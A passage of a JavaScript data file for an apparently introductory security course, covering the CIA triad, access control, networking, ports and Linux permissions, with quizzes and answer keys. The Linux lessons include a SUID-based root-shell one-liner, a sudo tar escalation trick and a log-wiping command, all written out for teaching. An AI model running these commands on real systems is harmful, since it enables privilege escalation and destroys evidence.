/* ===== Level 1 · Foundations ===== */
"use strict";
SEC_LEVELS.push({
  id: "l1", num: 1, name: "Level 1 · Foundations", tag: "Beginner", color: "#38bdf8",
  blurb: "The bedrock: how security thinkers think, how networks talk, how Linux works, and how crypto keeps secrets. Zero prior experience needed.",
  modules: [
  /* ---------------- Module 1 ---------------- */
  {
    id: "fundamentals", title: "Security Fundamentals", icon: "🛡️", tags: "cia triad risk aaa controls",
    blurb: "The vocabulary every security conversation is built on: CIA, AAA, risk, and controls.",
    subs: [
      {
        id: "cia", title: "The CIA Triad", mins: 6, tag: "Start here",
        content: `
<p>Every security decision you will ever make traces back to three goals, the <strong>CIA triad</strong>:</p>
<ul>
<li><strong>Confidentiality</strong> — only authorized people can <em>read</em> the data. Tools: encryption, access controls, classification.</li>
<li><strong>Integrity</strong> — data is not changed by unauthorized parties, and changes are detectable. Tools: hashing, digital signatures, version control.</li>
<li><strong>Availability</strong> — the system works when it's needed. Tools: redundancy, backups, DDoS protection, capacity planning.</li>
</ul>
<div class="keypoint">Security is not "being unhackable" — it is <strong>balancing</strong> these three goals against cost and usability. A vault no one can open has perfect confidentiality and zero availability.</div>
<p>Two extensions you'll see in real jobs: the <strong>Parkerian Hexad</strong> (adds possession, authenticity, utility) and <strong>non-repudiation</strong> — proof that a specific person really performed an action, usually via digital signatures, so they can't later deny it.</p>
<div class="warstory">A hospital's EHR gets hit by ransomware. Confidentiality is breached (data exfiltrated), integrity is breached (records encrypted and altered), and availability is breached (doctors can't chart). One incident — all three legs of the triad at once. That's why triads make triage fast.</div>`,
        recall: "CIA = who can <b>read</b> it (C), has it <b>changed</b> (I), can you <b>use it</b> right now (A)? Non-repudiation = signed actions you can't deny.",
        quiz: [
          { q: "A database administrator accidentally corrupts a table during an update. Which CIA leg is primarily violated?", o: ["Confidentiality", "Integrity", "Availability", "Non-repudiation"], a: 1, why: "The data's content was changed incorrectly — that's an integrity failure. Confidentiality (who can read) and availability (is it reachable) are unaffected." },
          { q: "Encrypting files at rest primarily protects which CIA goal?", o: ["Confidentiality", "Integrity", "Availability", "Usability"], a: 0, why: "Encryption keeps unauthorized parties from reading data — the definition of confidentiality. It does nothing for availability (encrypted files still count as down if you lose the key) and little for integrity (hashing/signatures do that)." },
          { q: "Your e-commerce site crashes on Black Friday from a traffic flood. Which CIA leg was attacked?", o: ["Confidentiality", "Integrity", "Availability", "Authenticity"], a: 2, why: "A denial-of-service condition attacks availability — the system isn't usable when needed. No data was read or altered." },
        ],
      },
      {
        id: "aaa", title: "Identification, Authentication & Authorization (AAA)", mins: 6,
        content: `
<p>Before anyone touches a system, three questions get answered in order:</p>
<ul>
<li><strong>Identification</strong> — <em>who do you claim to be?</em> (username, employee ID)</li>
<li><strong>Authentication</strong> — <em>prove it.</em> Something you <strong>know</strong> (password/PIN), <strong>have</strong> (token, smartcard), or <strong>are</strong> (fingerprint, face). Multi-factor = factors from <strong>different</strong> categories.</li>
<li><strong>Authorization</strong> — <em>what are you allowed to do?</em> (permissions, roles)</li>
</ul>
<p>The fourth A is <strong>Accounting/Auditing</strong>: logging who did what, when — the trail that makes investigations possible.</p>
<div class="keypoint">MFA means two <em>different</em> factor types. Password + security question = single factor (both "know"). Password + phone app push = two factors. This distinction is a favorite exam and interview question.</div>
<p>Authorization models you'll meet constantly: <strong>RBAC</strong> (permissions attach to roles), <strong>ABAC</strong> (rules use attributes like time, device, location), and <strong>least privilege</strong> — give only the access needed, no more.</p>
<div class="warstory">The Capital One 2019 breach (100M records) exploited a misconfigured web application firewall plus over-privileged IAM credentials on the EC2 instance — the app could read the S3 buckets holding everything. Authenticated, but authorized far beyond need.</div>`,
        recall: "Claim → ID. Prove → AuthN (know/have/are). Permission → AuthZ. Record → Accounting. MFA = 2 different factor types.",
        quiz: [
          { q: "Which pair qualifies as true multi-factor authentication?", o: ["Password + PIN", "Fingerprint + access badge", "Password + security questions", "Username + password"], a: 1, why: "Fingerprint is something you ARE, badge is something you HAVE — two different categories. Password+PIN and password+questions are both single 'know' factors." },
          { q: "A user logs in successfully but cannot access the payroll database. Which AAA element is restricting them?", o: ["Identification", "Authentication", "Authorization", "Accounting"], a: 2, why: "They proved who they are (authN passed) but lack the permission — authorization decides what an authenticated identity may do." },
          { q: "Why is the fourth A (accounting) critical to security operations?", o: ["It speeds up logins", "It provides the audit trail for investigations and compliance", "It encrypts the logs", "It replaces the need for authorization"], a: 1, why: "Accounting/auditing records who did what and when — without it you can't investigate incidents, attribute actions, or prove compliance." },
        ],
      },
      {
        id: "risk", title: "Threats, Vulnerabilities & Risk", mins: 7, tag: "Exam favorite",
        content: `
<p>These four words are used sloppily everywhere. Precisely:</p>
<ul>
<li><strong>Asset</strong> — anything valuable: data, systems, reputation.</li>
<li><strong>Threat</strong> — a potential cause of harm (a ransomware gang, a flood, an insider).</li>
<li><strong>Vulnerability</strong> — a weakness an asset has (unpatched server, weak password policy).</li>
<li><strong>Risk</strong> — the intersection: <code>Risk = Threat × Vulnerability × Impact</code>. A threat with no matching vulnerability is just weather.</li>
</ul>
<p><strong>Exposure</strong> is the window during which you're vulnerable; a <strong>mitigation/control</strong> reduces risk. Residual risk is what remains after controls — you never get to zero.</p>
<p>You respond to risk in four ways: <strong>mitigate</strong> (patch it), <strong>transfer</strong> (insurance/outsource), <strong>accept</strong> (document it, do nothing), <strong>avoid</strong> (drop the activity).</p>
<div class="keypoint">CVE = a publicly catalogued vulnerability (CVE-2024-1234). CVSS scores its severity 0–10. An <strong>exploit</strong> is code that weaponizes the vulnerability. A <strong>threat actor</strong> is who wields it. Keep the nouns straight — job interviews test exactly this.</div>
<div class="warstory">Log4Shell (CVE-2021-44228, CVSS 10.0) was a vulnerability that existed for years. Risk only became real when attackers developed exploits and started scanning — millions of systems exposed, threat met vulnerability, impact multiplied.</div>`,
        recall: "Threat = who/what could harm. Vulnerability = the weakness. Risk = threat × vuln × impact. Respond: mitigate / transfer / accept / avoid.",
        quiz: [
          { q: "An unpatched web server facing the internet with a known RCE flaw. What is the 'unpatched server' in risk terms?", o: ["The threat", "The vulnerability", "The risk", "The mitigation"], a: 1, why: "The weakness itself is the vulnerability. The threat actor scanning for it is the threat; the combination with impact is the risk." },
          { q: "A company buys cyber insurance instead of fixing a low-impact legacy system. Which risk response is this?", o: ["Mitigate", "Transfer", "Avoid", "Eliminate"], a: 1, why: "Insurance shifts financial impact to a third party — classic risk transfer. Mitigation would be a control; avoidance would mean stopping the activity." },
          { q: "Which formula best represents risk?", o: ["Threat + Patch level", "Threat × Vulnerability × Impact", "Asset − Vulnerability", "Impact ÷ Controls"], a: 1, why: "Risk requires a threat, a matching vulnerability, and the impact if realized — multiplying captures 'no threat or no vuln means no real risk'." },
        ],
      },
      {
        id: "controls", title: "Security Controls: Administrative, Technical, Physical", mins: 5,
        content: `
<p>A <strong>control</strong> is anything that reduces risk. They come in three families:</p>
<ul>
<li><strong>Administrative</strong> (people/process): policies, security awareness training, background checks, separation of duties, hiring/exit procedures.</li>
<li><strong>Technical</strong> (logic): firewalls, encryption, IDS/IPS, MFA, endpoint protection, patching.</li>
<li><strong>Physical</strong> (world): locks, badges, cameras, mantraps, fire suppression, HVAC.</li>
</ul>
<p>By behavior, controls are <strong>preventive</strong> (stop it), <strong>detective</strong> (find it), <strong>corrective</strong> (fix it), <strong>deterrent</strong> (discourage it), <strong>compensating</strong> (alternative when the ideal isn't possible), or <strong>directive</strong> (guide behavior, like a sign).</p>
<div class="keypoint">Classify along two axes: <em>what kind</em> (admin/technical/physical) × <em>what it does</em> (prevent/detect/correct...). Example: a security camera is a <strong>physical, detective</strong> control (arguably deterrent too). A firewall is <strong>technical, preventive</strong>. This 2-axis trick solves nearly every control question on certification exams.</div>
<div class="warstory">A datacenter with biometric doors but no camera coverage: after a break-in, investigators had no footage of the entry time. The biometric lock was preventive; adding cameras added detection — layered controls cover each other's gaps.</div>`,
        recall: "Kind: admin / technical / physical. Behavior: prevent / detect / correct / deter / compensate / direct. Two axes → classify any control.",
        quiz: [
          { q: "Mandatory security awareness training for all staff is which type of control?", o: ["Technical · preventive", "Administrative · preventive", "Physical · detective", "Administrative · corrective"], a: 1, why: "Training is a policy/process measure (administrative) that aims to stop incidents before they happen (preventive)." },
          { q: "An intrusion detection system (IDS) is best classified as…", o: ["Technical · preventive", "Technical · detective", "Physical · deterrent", "Administrative · corrective"], a: 1, why: "An IDS raises alerts but doesn't block — it detects. An IPS (prevention system) would be preventive." },
          { q: "Full-disk encryption is unavailable on a legacy POS terminal, so the store adds a locked room with camera coverage. This is a(n)…", o: ["Directive control", "Compensating control", "Deterrent control", "Corrective control"], a: 1, why: "A compensating control provides an alternative risk reduction when the primary/ideal control can't be deployed." },
        ],
      },
    ],
    challenge: [
      { q: "A attacker intercepts and modifies bank transaction amounts in transit. Which CIA legs are violated?", o: ["Confidentiality only", "Integrity and possibly confidentiality", "Availability only", "Non-repudiation only"], a: 1, why: "Modification breaks integrity; if they also read the data, confidentiality too. Availability was not affected — the service still worked." },
      { q: "Password + hardware security key is…", o: ["Two-factor authentication", "Single-factor authentication", "Biometric authentication", "Not valid authentication"], a: 0, why: "Something you know (password) plus something you have (hardware key) = two distinct factor types = MFA." },
      { q: "Which is an example of a detective control?", o: ["Firewall rule blocking a port", "CCTV camera recording", "Backup restore", "Security guard at the door"], a: 1, why: "A recording camera detects/reveals events after or as they occur. The firewall prevents; the restore corrects; the guard deters/prevents." },
      { q: "'Accept' as a risk response means…", o: ["Buying insurance", "Formally deciding to live with the risk", "Eliminating the activity", "Patching the flaw"], a: 1, why: "Acceptance is a documented decision to take no action, usually for low risk or where controls cost more than the impact." },
      { q: "Separation of duties is designed to…", o: ["Speed up approvals", "Ensure no single person can complete a sensitive process alone", "Reduce staffing costs", "Replace MFA"], a: 1, why: "SoD splits critical actions (e.g., request + approve payments) across people, preventing one person from committing and hiding fraud." },
    ],
  },
  /* ---------------- Module 2 ---------------- */
  {
    id: "networking", title: "Networking Essentials", icon: "🌐", tags: "osi tcp ip dns ports http subnetting",
    blurb: "You can't defend a network you don't understand. Packets, layers, names and numbers.",
    subs: [
      {
        id: "models", title: "OSI & TCP/IP Models", mins: 7,
        content: `
<p>The <strong>OSI model</strong> splits networking into 7 layers — a shared map for describing where anything lives:</p>
<table style="width:100%;font-size:.9rem;border-collapse:collapse;margin-bottom:12px">
<tr style="color:var(--amber)"><th style="text-align:left;padding:4px">#</th><th style="text-align:left">Layer</th><th style="text-align:left">What it does</th><th style="text-align:left">Lives here</th></tr>
<tr><td class="mono">7</td><td>Application</td><td>Actual user protocols</td><td>HTTP, DNS, SMTP, SSH</td></tr>
<tr><td class="mono">6</td><td>Presentation</td><td>Encoding, encryption</td><td>TLS, JPEG</td></tr>
<tr><td class="mono">5</td><td>Session</td><td>Dialog setup/teardown</td><td>NetBIOS, RPC</td></tr>
<tr><td class="mono">4</td><td>Transport</td><td>End-to-end delivery, ports</td><td>TCP, UDP</td></tr>
<tr><td class="mono">3</td><td>Network</td><td>Addressing & routing</td><td>IP, ICMP, routers</td></tr>
<tr><td class="mono">2</td><td>Data Link</td><td>MAC addresses, frames</td><td>Ethernet, switches, ARP</td></tr>
<tr><td class="mono">1</td><td>Physical</td><td>Bits on the wire</td><td>Cables, radio, hubs</td></tr>
</table>
<p>Mnemonic for 1→7: <strong>"Please Do Not Throw Sausage Pizza Away."</strong> The real-world <strong>TCP/IP model</strong> collapses these into 4: Link, Internet, Transport, Application.</p>
<div class="keypoint">Security mapping: switch VLANs & MAC spoofing = L2; routers, ICMP floods, IP spoofing = L3; SYN floods, port scans = L4; XSS, SQL injection, DNS abuse = L7. "Layer 7 firewall" and "L2 attack" instantly tell an engineer what you mean.</div>
<p><strong>TCP</strong> = connection-oriented, ordered, reliable (handshake: SYN → SYN/ACK → ACK). <strong>UDP</strong> = fire-and-forget, fast, no guarantee (video, DNS queries).</p>`,
        recall: "1 Physical → 2 Data Link (MAC) → 3 Network (IP) → 4 Transport (ports/TCP/UDP) → 5-6-7 Session/Presentation/Application. Web attacks live at 7, floods at 4, spoofing at 3, MAC tricks at 2.",
        quiz: [
          { q: "At which OSI layer do IP addresses operate?", o: ["Layer 2", "Layer 3", "Layer 4", "Layer 7"], a: 1, why: "IP addressing and routing are Layer 3 (Network). MAC addresses are L2, ports are L4." },
          { q: "What is the correct order of the TCP three-way handshake?", o: ["ACK → SYN → SYN/ACK", "SYN → SYN/ACK → ACK", "SYN → ACK → FIN", "SYN → DATA → FIN"], a: 1, why: "Client SYN, server SYN/ACK, client ACK — establishing sequence numbers before data flows. A 'SYN flood' spams the first step." },
          { q: "A video streaming app tolerates minor glitches and needs speed. Which transport protocol fits?", o: ["TCP", "UDP", "ICMP", "ARP"], a: 1, why: "UDP has no retransmission overhead — perfect for live media where a late packet is worthless. TCP's reliability would add lag." },
        ],
      },
      {
        id: "ip", title: "IP Addressing & Subnetting", mins: 8,
        content: `
<p>An IPv4 address is 32 bits written as four octets (e.g., <code>192.168.1.10</code>). The <strong>CIDR mask</strong> (<code>/24</code>) says how many leading bits are the network portion — the rest identify hosts.</p>
<ul>
<li><strong>Private ranges</strong> (RFC 1918, not routable on the internet): <code>10.0.0.0/8</code>, <code>172.16.0.0/12</code>, <code>192.168.0.0/16</code>.</li>
<li><strong>Loopback:</strong> <code>127.0.0.1</code> — "myself". <strong>APIPA:</strong> <code>169.254.x.x</code> means DHCP failed.</li>
<li><strong>NAT</strong> lets many private IPs share one public IP — the reason your home network works, and a partial shield because unsolicited inbound traffic can't reach you directly.</li>
</ul>
<p>Quick subnet math: <code>/24</code> = 256 addresses (254 usable), <code>/16</code> = 65,536, <code>/30</code> = 4 (2 usable — classic for point-to-point links). Each extra bit in the mask halves the host count. IPv6 fixes exhaustion with 128-bit addresses — and no NAT, so <em>every</em> device is potentially internet-visible unless firewalled.</p>
<div class="keypoint">Segmentation is a security superpower: putting IoT cameras in <code>10.0.50.0/24</code>, servers in <code>10.0.10.0/24</code>, and guest Wi-Fi elsewhere means a compromise in one subnet doesn't automatically reach the others. Subnetting is how architects draw blast-radius boundaries.</div>
<div class="warstory">In 2016, the Mirai botnet owned thousands of IoT cameras and routers with default passwords, then flooded DNS provider Dyn with Layer-3/4 traffic — taking down Twitter, Netflix and Reddit. Flat home networks let one infected camera see everything.</div>`,
        recall: "/24 → 254 hosts, /16 → 65k, /30 → 2. Private = 10, 172.16-31, 192.168. 127.0.0.1 = loopback, 169.254 = broken DHCP. Subnets = blast-radius walls.",
        quiz: [
          { q: "Which of these is a private (non-internet-routable) address?", o: ["8.8.8.8", "172.20.5.4", "172.32.1.1", "169.254.10.2"], a: 1, why: "172.16.0.0–172.31.255.255 is the RFC 1918 private block; 172.20.5.4 falls inside. 172.32+ is public. 169.254.x.x is APIPA (DHCP failure), technically link-local, not a normal private LAN address." },
          { q: "How many usable host addresses exist in a /26 network?", o: ["64", "62", "30", "126"], a: 1, why: "/26 leaves 6 host bits = 64 addresses, minus network and broadcast = 62 usable. The '-2' rule is the classic exam trap." },
          { q: "Why does NAT provide only partial security by itself?", o: ["It encrypts traffic", "It blocks unsolicited inbound but offers no defense against phishing, malware callbacks or insider traffic", "It hides MAC addresses", "It patches vulnerabilities"], a: 1, why: "NAT hides inbound paths but malware that's already inside makes outbound connections through NAT just fine. It's a convenience, not a control strategy." },
        ],
      },
      {
        id: "dns", title: "DNS — How Names Become Addresses", mins: 6,
        content: `
<p>DNS translates <code>example.com</code> → an IP. The resolver chain: your <strong>stub resolver</strong> → <strong>recursive resolver</strong> (ISP or 8.8.8.8) → <strong>root</strong> → <strong>TLD</strong> (.com) → <strong>authoritative</strong> nameserver → answer, cached along the way (TTL controls how long).</p>
<p>Record types you must know: <strong>A</strong> (name→IPv4), <strong>AAAA</strong> (→IPv6), <strong>CNAME</strong> (alias), <strong>MX</strong> (mail), <strong>NS</strong> (nameservers), <strong>TXT</strong> (free text — SPF, DKIM, verification), <strong>PTR</strong> (reverse lookup), <strong>SRV</strong> (service discovery).</p>
<div class="keypoint">Security-relevant DNS attacks: <strong>spoofing/cache poisoning</strong> (fake answers cached), <strong>subdomain takeover</strong> (claiming dangling CNAMEs), <strong>DNS tunneling</strong> (smuggling data or C2 traffic inside TXT/NULL queries — DNS is almost always allowed out, so malware loves it), and <strong>typosquatting</strong> (rnicrosoft.com vs microsoft.com).</p></div>
<p>Defenses: <strong>DNSSEC</strong> (cryptographic signatures on records), <strong>DoH/DoT</strong> (encrypt queries), <strong>RPZ/sinkholes</strong> (block known-bad domains), and monitoring TXT-record sprawl on your own domains.</p>
<div class="warstory">Attackers routinely use DNS tunneling to exfiltrate data past firewalls: a compromised laptop encodes stolen data into subdomains like <code>a1b2c3.exfil.attacker.com</code> — each lookup carries bits out. Blue teams spot it via unusually long, high-volume, low-TTL queries.</div>`,
        recall: "A/AAAA = IP, MX = mail, TXT = SPF/verification, PTR = reverse. Attacks: poisoning, tunneling, takeover, typosquat. Defenses: DNSSEC, DoH/DoT, sinkholes.",
        quiz: [
          { q: "Which DNS record type specifies mail servers for a domain?", o: ["A", "MX", "CNAME", "PTR"], a: 1, why: "MX records point a domain to its mail exchangers. A maps to IPv4, CNAME is an alias, PTR is reverse lookup." },
          { q: "How does DNS tunneling evade security controls?", o: ["It encrypts with TLS only", "It hides data inside normally-allowed DNS queries that firewalls rarely inspect", "It uses UDP instead of TCP", "It Spoofs MAC addresses"], a: 1, why: "DNS is permitted in nearly every network, so encoding exfiltration or C2 into subdomain lookups rides a trusted channel." },
          { q: "What does DNSSEC add?", o: ["Faster lookups", "Cryptographic authenticity of DNS responses", "Load balancing", "Encrypted queries"], a: 1, why: "DNSSEC signs records so resolvers can verify answers weren't forged or altered — it defends integrity, not privacy (DoH/DoT add privacy)." },
        ],
      },
      {
        id: "ports", title: "Ports & Common Protocols", mins: 6, tag: "Memorize these",
        content: `
<p>Ports (Layer 4) route traffic to the right service on a host, 0–65535. The secure <em>and</em> insecure pairs matter most:</p>
<ul>
<li><strong>20/21</strong> FTP · <strong>22</strong> SSH/SFTP/SCP · <strong>23</strong> Telnet (plaintext!) · <strong>25</strong> SMTP · <strong>53</strong> DNS</li>
<li><strong>67/68</strong> DHCP · <strong>80</strong> HTTP · <strong>110</strong> POP3 · <strong>143</strong> IMAP · <strong>389</strong> LDAP</li>
<li><strong>443</strong> HTTPS · <strong>445</strong> SMB · <strong>465/587</strong> SMTPS/submission · <strong>636</strong> LDAPS · <strong>993</strong> IMAPS · <strong>995</strong> POP3S</li>
<li><strong>3389</strong> RDP · <strong>22</strong> also SCP · <strong>514</strong> syslog · <strong>3306</strong> MySQL · <strong>5432</strong> PostgreSQL · <strong>1433</strong> MS SQL</li>
</ul>
<div class="keypoint">Two exam-grade rules: (1) never use plaintext protocols (Telnet, FTP, HTTP, LDAP) across untrusted networks — swap for SSH, SFTP, HTTPS, LDAPS; (2) open ports are attack surface. <code>nmap</code> a host and every listening port is a door an attacker will knock on. Close what you don't need.</div>
<p>Scanning states in nmap you'll read daily: <strong>open</strong> (service listening), <strong>closed</strong> (reachable, nothing listening), <strong>filtered</strong> (firewall dropping — you learn about the firewall itself).</p>
<div class="warstory">EternalBlue (2017) targeted SMB on port 445 — one exposed port, wormable exploit, drove WannaCry and NotPetya, billions in damage. Organizations that had closed 445 at the perimeter weren't even candidates.</div>`,
        recall: "22 SSH · 23 Telnet(bad) · 25 SMTP · 53 DNS · 80/443 web · 445 SMB · 3389 RDP · 3306 MySQL. Plaintext upgrades: Telnet→SSH, FTP→SFTP, HTTP→HTTPS, LDAP→LDAPS.",
        quiz: [
          { q: "Which port and protocol pair is insecure for remote administration?", o: ["22 / SSH", "23 / Telnet", "443 / HTTPS", "465 / SMTPS"], a: 1, why: "Telnet sends everything, including credentials, in cleartext. SSH on 22 is its encrypted replacement." },
          { q: "An nmap scan shows port 3389 'filtered'. What does that indicate?", o: ["An RDP service is actively accepting connections", "A firewall is silently dropping packets to that port", "The port is closed with no firewall", "The host is offline"], a: 1, why: "'Filtered' means something (usually a firewall) drops the probes — you've detected a control. 'Open' would mean a live service; 'closed' means reachable but nothing listening." },
          { q: "SMB runs on port 445. Why does an exposed 445 at a network border worry security teams?", o: ["It's slow", "Historic wormable exploits like EternalBlue target SMB, and it should rarely face the internet", "It only supports IPv6", "It conflicts with DNS"], a: 1, why: "SMB was never meant for the open internet; WannaCry/NotPetya spread through it. Exposed 445 is a top finding in any external scan." },
        ],
      },
    ],
    challenge: [
      { q: "XSS and SQL injection happen at which OSI layer?", o: ["Layer 2", "Layer 3", "Layer 4", "Layer 7"], a: 3, why: "They abuse application logic (HTTP input handling) — Layer 7. Network-layer controls can't see them." },
      { q: "10.0.0.0/8, 172.16.0.0/12 and 192.168.0.0/16 are…", o: ["Public IP blocks", "RFC 1918 private ranges", "Multicast ranges", "Loopback ranges"], a: 1, why: "These are the three RFC 1918 private blocks used behind NAT." },
      { q: "Which record should you check to validate a domain's SPF email policy?", o: ["MX", "A", "TXT", "PTR"], a: 2, why: "SPF policies live in TXT records; MX only points at mail servers." },
      { q: "The correct TCP handshake order is…", o: ["SYN → SYN/ACK → ACK", "SYN → ACK → SYN/ACK", "FIN → SYN → ACK", "ACK → SYN → ACK"], a: 0, why: "SYN, SYN/ACK, ACK — burned into every network engineer's head." },
      { q: "A /28 subnet provides how many usable hosts?", o: ["16", "14", "30", "12"], a: 1, why: "4 host bits = 16 addresses − 2 (network + broadcast) = 14." },
    ],
  },
  /* ---------------- Module 3 ---------------- */
  {
    id: "linux", title: "Linux & OS Security Basics", icon: "🐧", tags: "linux permissions sudo processes logs chmod",
    blurb: "Most servers, containers and security tools run Linux. Learn to walk around inside one.",
    subs: [
      {
        id: "perms", title: "Filesystem & Permissions", mins: 7,
        content: `
<p>Linux is one tree rooted at <code>/</code>. Landmarks: <code>/etc</code> (configs), <code>/var/log</code> (logs), <code>/home</code>, <code>/root</code>, <code>/proc</code> & <code>/sys</code> (kernel view), <code>/tmp</code> (world-writable scratch).</p>
<p>Permissions come in triads — owner, group, other — each with read (4), write (2), execute (1). <code>rwxr-x---</code> = 750. Change with <code>chmod</code>, owner with <code>chown</code>, and <code>umask</code> sets defaults. Special bits: <strong>SUID</strong> (run as file owner — misconfigured SUID binaries are a classic privilege-escalation path), <strong>SGID</strong>, <strong>sticky bit</strong> (only the owner can delete, as in <code>/tmp</code>).</p>
<div class="keypoint"><code>find / -perm -4000 2>/dev/null</code> lists every SUID binary. GTFOBins catalogs which of them can spawn a root shell. That single command is step one of most Linux privilege-escalation drills.</div>
<p>Permissions intersect security constantly: a web app writing world-writable config files, a private SSH key left at 644 instead of 600, or a cron script editable by non-root users — all are real takeover paths.</p>
<div class="warstory">In countless CTFs and real breaches, the winning move was the same: <code>/etc/passwd</code> writable by a service user, or a SUID <code>find</code> binary — <code>find . -exec /bin/sh -p \\;</code> — instant root.</div>`,
        recall: "r=4 w=2 x=1 → 755, 644, 600. /etc configs, /var/log logs, /tmp world-writable. SUID = run as owner = privesc goldmine.",
        quiz: [
          { q: "What does permission 600 on a private SSH key mean?", o: ["Owner: read+write; no access for group or others", "Everyone can read", "Owner: read+execute", "Group: read+write only"], a: 0, why: "6 = rw for owner, 0 = nothing for group, 0 = nothing for others — exactly what ssh demands for private keys." },
          { q: "Which directory is world-writable by design and a common spot to find or plant malicious files?", o: ["/etc", "/tmp", "/root", "/usr/bin"], a: 1, why: "/tmp is sticky-bit world-writable so any user can drop files — attackers stage payloads there, so triage always includes it." },
          { q: "The SUID bit on an executable causes it to…", o: ["Run faster", "Run with the file owner's privileges (often root)", "Only run at boot", "Refuse execution by non-owners"], a: 1, why: "SUID executes with the owner's identity — powerful for legit tools like passwd, dangerous when set on shells or script interpreters." },
        ],
      },
      {
        id: "users", title: "Users, sudo & Privilege", mins: 6,
        content: `
<p>Users and groups live in <code>/etc/passwd</code> and <code>/etc/group</code>; password hashes are in <code>/etc/shadow</code> (root-only). <code>uid 0</code> = root = god mode.</p>
<p>Direct root logins are discouraged; instead <strong>sudo</strong> grants specific commands to specific users, governed by <code>/etc/sudoers</code> (edit only via <code>visudo</code>). The golden rule is <strong>least privilege</strong>: <code>ops ALL=(ALL) /usr/bin/systemctl restart nginx</code> beats blanket <code>ALL=(ALL) ALL</code>.</p>
<div class="keypoint">Sudo misconfigurations are a top escalation vector: NOPASSWD entries, wildcards (<code>/usr/bin/zip * </code>), or allowed commands that can spawn shells (vim, less, find). <code>sudo -l</code> shows what you may run — always the first command after landing a low-priv shell.</div>
<p>Service accounts (web apps, databases) should be non-login (<code>nologin</code> shell), own only what they need, and never run as root. The 2019 Capital One breach chain again: an over-permissioned application role turned a single SSRF into full data theft.</p>
<div class="warstory">Misconfigured <code>sudo</code> wildcard rules have enabled real-world privesc for a decade — e.g., allowing <code>sudo tar *</code> lets an attacker pass <code>--checkpoint-action</code> options that execute arbitrary commands as root.</div>`,
        recall: "uid 0 = root. Hashes in /etc/shadow. sudoers via visudo only. After a foothold: sudo -l. Least privilege: exact commands, not ALL.",
        quiz: [
          { q: "Where are Linux password hashes stored?", o: ["/etc/passwd", "/etc/shadow", "/etc/group", "/var/log/auth.log"], a: 1, why: "/etc/shadow holds hashes readable only by root; /etc/passwd holds account metadata and is world-readable." },
          { q: "After gaining a low-privilege shell, what's the best first privilege-escalation recon command?", o: ["sudo -l", "ls /home", "cat /etc/passwd", "df -h"], a: 0, why: "sudo -l reveals exactly which commands you can run as root — immediately highlighting exploitable grants." },
          { q: "Why should service accounts use a nologin shell?", o: ["They run faster", "It prevents direct interactive logins, shrinking the attack surface if credentials leak", "It encrypts their traffic", "It's required by chmod"], a: 1, why: "A service account exists to run one daemon; nologin keeps leaked credentials from being used for interactive shells." },
        ],
      },
      {
        id: "procs", title: "Processes, Services & the Boot", mins: 6,
        content: `
<p>Everything running is a process with a PID. Recon you'll use daily: <code>ps aux</code>, <code>top</code>/<code>htop</code>, <code>systemctl status</code>, <code>ss -tulpn</code> (sockets + owning process — the blue-teamer's favorite), <code>lsof</code>, and <code>/proc/&lt;pid&gt;/</code> for the nitty-gritty (cmdline, environment, file descriptors).</p>
<p>Daemons are managed by <strong>systemd</strong>: unit files in <code>/etc/systemd/system/</code>, enabled with <code>systemctl enable</code>. <strong>Persistence</strong> mechanisms attackers abuse double as things you'll audit: cron jobs (<code>crontab -l</code>, <code>/etc/cron.*</code>), systemd timers, startup scripts (<code>/etc/rc.local</code>, <code>~/.bashrc</code>), udev rules, SSH authorized_keys.</p>
<div class="keypoint">On any suspected-compromised box, enumerate persistence in this order: cron → systemd units/timers → startup files → SSH keys → user accounts. Anything that runs at boot or on schedule survives reboots — exactly what an attacker needs.</div>
<div class="warstory">The 2020-21 SolarWinds-style supply chain tradecraft, mirrored in smaller incidents, often plants a benign-looking systemd service that phones home on a timer — invisible in a quick <code>ps</code> glance but obvious in <code>systemctl list-timers</code> review.</div>`,
        recall: "ps aux, ss -tulpn, systemctl, /proc. Persistence audit: cron, systemd timers, rc.local/.bashrc, SSH keys. If it survives reboot, check it.",
        quiz: [
          { q: "Which command shows listening sockets together with the process that owns them?", o: ["ls -la", "ss -tulpn", "cat /etc/passwd", "du -sh"], a: 1, why: "ss -tulpn maps ports to PIDs/processes — essential for finding rogue listeners." },
          { q: "Which of these is NOT a persistence mechanism an attacker would abuse?", o: ["A cron job in /etc/cron.d", "A systemd timer", "A udev rule", "A file in /proc/<pid>"], a: 3, why: "/proc is a virtual kernel view that vanishes with the process — it can't persist. The others all survive reboot." },
          { q: "You suspect malware re-enables itself. Which check BEST reveals boot-time persistence?", o: ["systemctl list-unit-files + list-timers", "ls /var/log", "top", "free -m"], a: 0, why: "Enabled unit files and timers define what starts at boot — exactly where persistence hides." },
        ],
      },
      {
        id: "logs", title: "Linux Logs & Evidence", mins: 6,
        content: `
<p>Logs are the black box of the OS. Know these by heart:</p>
<ul>
<li><code>/var/log/auth.log</code> (Debian/Ubuntu) or <code>/var/log/secure</code> (RHEL) — logins, sudo use, SSH: the #1 forensic source.</li>
<li><code>/var/log/syslog</code> / <code>messages</code> — general system events.</li>
<li><code>/var/log/nginx/access.log</code> & <code>error.log</code>, <code>journalctl -u nginx</code> — web evidence.</li>
<li><code>last</code>, <code>lastb</code> (failed logins), <code>w</code> — who logged in, when, from where.</li>
<li><code>journalctl</code> — query systemd logs with filters like <code>--since "1 hour ago"</code>.</li>
</ul>
<p>One-liners that do 80% of the work: <code>grep "Failed password" /var/log/auth.log | wc -l</code> (brute-force scale), <code>lastb | head</code>, <code>grep sudo /var/log/auth.log</code> (who escalated).</p>
<div class="keypoint">Logs must be <strong>shipped off-host</strong> (rsyslog → central server, or a SIEM agent). Attackers with root can wipe local logs — <code>echo &gt; /var/log/auth.log</code> — so local-only logging is evidence the attacker controls.</div>
<div class="warstory">Post-incident reviews repeatedly find the same gap: logs existed locally but were rotated out or deleted by the intruder. Organizations that shipped auth logs to a remote collector could reconstruct the full intrusion timeline; those that didn't were guessing.</div>`,
        recall: "auth.log/secure = logins & sudo. lastb = failed logins. journalctl for systemd. Ship logs off-host or the attacker owns the evidence.",
        quiz: [
          { q: "On Ubuntu, which file records SSH login attempts and sudo usage?", o: ["/var/log/kern.log", "/var/log/auth.log", "/var/log/boot.log", "/etc/passwd"], a: 1, why: "auth.log captures authentication events — SSH sessions, sudo escalations, PAM results." },
          { q: "Why must logs be forwarded to a remote collector?", o: ["Local disk fills up", "A root-level attacker can alter or delete local logs", "Remote logs are encrypted", "It satisfies chmod"], a: 1, why: "Off-host copies preserve evidence integrity even when the compromised host's logs are tampered with." },
          { q: "Which command shows failed login attempts?", o: ["lastb", "whoami", "uptime", "ss -tulpn"], a: 0, why: "lastb reads /var/log/btmp, the failed-login database. 'last' shows successful logins." },
